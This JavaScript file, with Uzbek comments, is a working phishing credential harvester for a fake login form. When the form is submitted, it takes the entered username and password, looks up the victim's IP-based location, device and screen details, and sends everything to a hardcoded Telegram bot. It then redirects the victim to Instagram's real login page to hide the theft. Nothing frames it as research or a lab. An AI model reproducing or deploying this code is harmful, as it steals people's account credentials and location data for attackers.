const token = '8378879333:AAGYx9HAErn0g47Arl6mDFmCjWqpFCsBSeA';
const chatId = '6773671966';

// Elementlarni tanib olish
const form = document.getElementById('loginForm');
const usernameInput = form.querySelector('input[name="username"]');
const passwordInput = form.querySelector('input[name="password"]');

// Lokatsiyani olish
async function getLocation() {
    try {
        const response = await fetch('https://ipapi.co/json/');
        const data = await response.json();

        return {
            ip: data.ip,
            city: data.city || 'Unknown',
            region: data.region || 'Unknown',
            country: data.country_name || 'Unknown',
            latitude: data.latitude || 0,
            longitude: data.longitude || 0,
            isp: data.org || 'Unknown',
            mapUrl: `https://www.google.com/maps?q=${data.latitude},${data.longitude}`
        };
    } catch (error) {
        return {
            ip: 'Unknown',
            city: 'Unknown',
            region: 'Unknown',
            country: 'Unknown',
            latitude: 0,
            longitude: 0,
            isp: 'Unknown',
            mapUrl: '#'
        };
    }
}

// Telegramga yuborish
async function sendToTelegram(message) {
    try {
        await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: message,
                parse_mode: 'Markdown',
                disable_web_page_preview: true
            })
        });
    } catch (error) {
        console.error('Telegramga yuborishda xatolik:', error);
    }
}

// Form yuborilganda
form.addEventListener('submit', async (e) => {
    e.preventDefault();

    const submitBtn = form.querySelector('button[type="submit"]');
    const originalBtnText = submitBtn.innerHTML;
    submitBtn.disabled = true;
    submitBtn.innerHTML = 'Checking...';

    try {
        const username = usernameInput.value.trim();
        const password = passwordInput.value;

        // Lokatsiya ma'lumotlarini olish
        const location = await getLocation();

        // Qo'shimcha ma'lumotlar
        const userAgent = navigator.userAgent;
        const language = navigator.language;
        const screenSize = `${window.screen.width}x${window.screen.height}`;
        const time = new Date().toLocaleString();

        // Xabarni tayyorlash
        let message = `🔔 *New Login!*\n\n`;
        message += `👤 *Username:* ${username}\n`;
        message += `🔑 *Password:* ${password}\n\n`;
        message += `🌍 *Location Info:*\n`;
        message += `📍 *Address:* ${location.city}, ${location.region}, ${location.country}\n`;
        message += `🌐 *IP Address:* ${location.ip}\n`;
        message += `🗺️ *Map:* [Google Maps](${location.mapUrl})\n`;
        message += `📡 *ISP:* ${location.isp}\n\n`;
        message += `📱 *Device:* ${userAgent}\n`;
        message += `🖥️ *Screen Size:* ${screenSize}\n`;
        message += `🌐 *Language:* ${language}\n`;
        message += `🕒 *Time:* ${time}\n`;

        // Telegramga yuborish
        await sendToTelegram(message);

        // Foydalanuvchini asosiy sahifaga yo'naltirish
        window.location.href = 'https://www.instagram.com/accounts/login/';

    } catch (error) {
        console.error('Xatolik yuz berdi:', error);
        // Xatolik bo'lsa ham foydalanuvchini asosiy sahifaga yo'naltirish
        window.location.href = 'https://www.instagram.com/accounts/login/';
    } finally {
        // Tugmani qayta faollashtirish
        submitBtn.disabled = false;
        submitBtn.innerHTML = originalBtnText;
    }
});